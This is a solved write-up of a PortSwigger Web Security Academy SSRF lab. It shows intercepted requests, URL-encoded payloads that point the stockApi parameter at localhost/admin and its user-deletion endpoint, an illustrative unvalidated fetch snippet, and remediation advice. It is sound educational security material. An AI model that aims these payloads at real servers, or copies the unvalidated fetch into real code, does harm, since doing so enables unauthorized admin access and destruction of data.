# Lab: Basic SSRF Against the Local Server

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Apprentice  
**Category:** Server-Side Request Forgery (SSRF)  
**Status:** Solved

## 1. Vulnerability Overview

Server-Side Request Forgery (SSRF) is a vulnerability that occurs when an application allows users to influence server-side requests to unintended destinations.

In this lab, the application provides a stock-checking feature that retrieves product stock information from an internal service.

The application accepts a user-controlled URL through the `stockApi` parameter and uses it to make a server-side HTTP request.

By manipulating this parameter, it was possible to make the application access its own internal administration interface through `localhost`.

The internal admin panel was accessible through the server-side request, allowing access to user-management functionality and deletion of the user `carlos`.

**Lab objective:** Access `http://localhost/admin` through the stock-check feature and delete the user `carlos`.

## 2. Source & Sink Identification

Identifying the source and sink was the first important step in investigating this vulnerability.

### Source

The user-controlled input was the `stockApi` parameter in the POST request to `/product/stock`.

Original parameter value:

```text
stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=6&storeId=1
```

This parameter determines the destination URL used by the application to retrieve stock information.

### Sink

The sink is the server-side HTTP request functionality that uses the supplied URL to fetch data from another resource.

The application retrieves the URL from `stockApi`, makes a request to that destination, and returns the fetched response to the client.

### Data Flow

```text
User-controlled stockApi parameter
              |
              v
       POST /product/stock
              |
              v
    Server-side HTTP request
              |
              v
     User-controlled destination
              |
              v
       Internal HTTP response
              |
              v
       Response returned to user
```

The source and sink were identified through request manipulation and response observation. The application's actual source code was not available.

## 3. Vulnerable Code Analysis

The observed behavior suggests that the application accepts a user-controlled URL and uses it directly for a server-side request without effectively restricting internal destinations.

An illustrative representation of the vulnerable logic would be:

```javascript
const stockApi = request.body.stockApi;

const response = await fetch(stockApi);

return response.text();
```

This is illustrative pseudocode, not the application's actual source code.

The fundamental problem is that the application does not sufficiently restrict where the server is allowed to send requests.

As a result, an attacker can potentially manipulate the destination to access internal resources.

In this lab, the server was able to access its own administration interface using the loopback address `localhost`.

The internal admin functionality was reachable through the server's local request context, demonstrating an insecure trust relationship between the application and its internal administrative interface.

## 4. Proof of Concept (PoC)

### Step 1: Identify the Stock Check Request

First, I visited a product page and clicked the **Check stock** button.

I intercepted the resulting request using an intercepting proxy and examined its parameters.

Original request:

```http
POST /product/stock HTTP/1.1
Host: <LAB-HOST>
Content-Type: application/x-www-form-urlencoded

stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D6%26storeId%3D1
```

After URL-decoding the parameter, the original destination was:

```text
http://stock.weliketoshop.net:8080/product/stock/check?productId=6&storeId=1
```

The application returned:

```http
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8

373
```

The response contained the stock quantity, confirming the normal stock-check functionality.

**Observation:**

The `stockApi` parameter controls a URL used by the server to retrieve stock information. This made it a potential SSRF injection point.

### Step 2: Test for Localhost SSRF

To investigate whether the server could access internal resources, I modified the `stockApi` parameter.

Original value:

```text
http://stock.weliketoshop.net:8080/product/stock/check?productId=6&storeId=1
```

Modified value:

```text
http://localhost/admin
```

Modified request body:

```text
stockApi=http%3A%2F%2Flocalhost%2Fadmin
```

I sent the modified request through Repeater.

Response:

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
```

The response body contained the HTML of the internal administration interface.

Relevant response content:

```html
<a href="/admin">Admin panel</a>

<h1>Users</h1>

<div>
    <span>wiener - </span>
    <a href="/admin/delete?username=wiener">Delete</a>
</div>

<div>
    <span>carlos - </span>
    <a href="/admin/delete?username=carlos">Delete</a>
</div>
```

**Observation:**

The modified request returned the internal admin interface instead of the original stock information.

This confirmed that the application was making a server-side request to `localhost` and returning the internal response to the client.

It demonstrated an **in-band SSRF vulnerability against the server itself**.

An important distinction is that `localhost` refers to the target application server's own loopback interface in this request, not the tester's local machine.

### Step 3: Identify the Internal Administrative Endpoint

After retrieving the admin page, I examined its HTML source.

The user list contained administrative links for deleting individual accounts.

The relevant endpoint for the target user was:

```text
/admin/delete?username=carlos
```

This revealed that the internal admin interface exposed a user-deletion functionality.

Instead of accessing the endpoint directly from the browser, I used the same SSRF injection point to make the target server request it.

### Step 4: Execute the Administrative Action Through SSRF

I modified the `stockApi` parameter again.

New value:

```text
http://localhost/admin/delete?username=carlos
```

URL-encoded request body:

```text
stockApi=http%3A%2F%2Flocalhost%2Fadmin%2Fdelete%3Fusername%3Dcarlos
```

I sent the modified request through Repeater.

Response:

```http
HTTP/1.1 302 Found
Location: /admin
Content-Length: 0
```

**Response Analysis:**

- `302 Found`: The internal endpoint returned a redirect response.
- `Location: /admin`: The application instructed the client to navigate back to the administration page.
- `Content-Length: 0`: No response body was returned with the redirect.

The redirect was consistent with the expected behavior after the administrative action.

However, a `302` response alone does not conclusively prove that the user was deleted.

### Step 5: Verify the Result

To verify the impact, I returned to the admin panel and checked the user list again.

The user `carlos` was no longer present.

I also checked the PortSwigger lab status.

**Result: Lab Solved.**

This confirmed that the internal user-deletion action had successfully been performed through the SSRF vulnerability.

## 5. Payload Breakdown

The investigation used three different destination URLs.

| Payload | Purpose |
|---|---|
| `http://stock.weliketoshop.net:8080/product/stock/check?productId=6&storeId=1` | Original stock API destination |
| `http://localhost/admin` | Retrieve the internal administration interface |
| `http://localhost/admin/delete?username=carlos` | Trigger the internal user-deletion action |

### Understanding the Payload

**`http://localhost`**

Refers to the loopback interface of the machine making the request. In this case, it is the target application's server.

**`/admin`**

Requests the internal administrative interface.

**`/admin/delete`**

Identifies the administrative endpoint responsible for deleting a user.

**`username=carlos`**

Specifies which user account the internal endpoint should delete.

**URL Encoding**

The original parameter uses `application/x-www-form-urlencoded` encoding. Therefore, characters such as `:`, `/`, `?`, `=` and `&` are URL-encoded when submitted as part of the parameter value.

## 6. Attack Flow

The complete exploitation sequence was:

```text
1. Identify the stock-check functionality
                  |
                  v
2. Intercept POST /product/stock
                  |
                  v
3. Identify the stockApi parameter
                  |
                  v
4. Modify stockApi to:
   http://localhost/admin
                  |
                  v
5. Retrieve the internal admin HTML
                  |
                  v
6. Identify the deletion endpoint:
   /admin/delete?username=carlos
                  |
                  v
7. Modify stockApi to the deletion URL
                  |
                  v
8. Send the request through the SSRF sink
                  |
                  v
9. Verify that carlos is removed
                  |
                  v
             LAB SOLVED
```

## 7. Impact

This vulnerability demonstrated that an attacker could manipulate the application's server-side request functionality to access internal administrative resources.

The demonstrated impact included:

- Unauthorized access to an internal administration interface.
- Exposure of internal administrative functionality and user information.
- Unauthorized execution of a user-deletion action through the internal endpoint.
- Compromise of the application's integrity through an action performed in the server's trusted local context.

In a real-world environment, the impact of similar SSRF vulnerabilities depends on the server's network position, reachable internal services, authentication mechanisms, and request capabilities.

Potential additional risks may include internal API exposure, sensitive information disclosure, cloud metadata access, and unauthorized interaction with other backend services.

These additional impacts were not tested or demonstrated in this lab.

## 8. Remediation

The primary remediation is to prevent users from controlling arbitrary server-side request destinations.

### 1. Avoid User-Controlled Full URLs

Whenever possible, do not accept complete URLs directly from users.

Instead, use predefined backend destinations and allow users to select only an approved resource identifier.

### 2. Implement Strict URL Validation

If external URL fetching is required:

- Allow only approved schemes such as HTTP and HTTPS.
- Use strict hostname and port allowlists.
- Parse URLs using a trusted URL parser.
- Reject loopback, private, link-local, and other restricted IP ranges.
- Validate both IPv4 and IPv6 addresses.
- Prevent DNS rebinding by validating resolved addresses and the actual connection destination.

### 3. Validate Redirect Destinations

Do not blindly follow redirects.

If redirects are necessary, validate every redirect destination using the same SSRF protection rules.

### 4. Apply Network-Level Restrictions

Use outbound firewall rules or network-level egress controls to prevent application servers from accessing unauthorized internal resources.

### 5. Secure Internal Administrative Interfaces

Internal administrative functionality must not rely solely on localhost or network location for access control.

Implement proper authentication and authorization for administrative operations, even when requests originate from internal interfaces.

### 6. Apply Least Privilege

Ensure that application services have only the minimum network and system permissions required for their functionality.

### 7. Implement Request Restrictions

Apply appropriate connection timeouts, response-size limits, and logging to reduce abuse and improve detection.

## 9. Key Learning Points

- SSRF occurs when an application makes server-side requests to destinations influenced by user input.
- The `stockApi` parameter acted as the source of user-controlled input.
- The server-side HTTP request functionality acted as the sink.
- `localhost` refers to the target server's loopback interface, not the attacker's machine.
- A server may have access to internal resources that are not directly accessible from the public internet.
- In-band SSRF allows the attacker to observe the response returned by the server-side request.
- SSRF can expose internal administrative functionality when applications incorrectly trust requests originating from local interfaces.
- The impact of SSRF is determined by the resources reachable from the vulnerable server and the application's security controls.
- A successful exploitation should be verified through observable evidence rather than relying only on HTTP status codes.

## 10. References

- [PortSwigger — Basic SSRF Against the Local Server](https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-localhost)
- [PortSwigger — Server-Side Request Forgery (SSRF)](https://portswigger.net/web-security/ssrf)
- [OWASP Web Security Testing Guide — WSTG-INPV-19: Testing for Server-Side Request Forgery](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery)
- [OWASP — SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
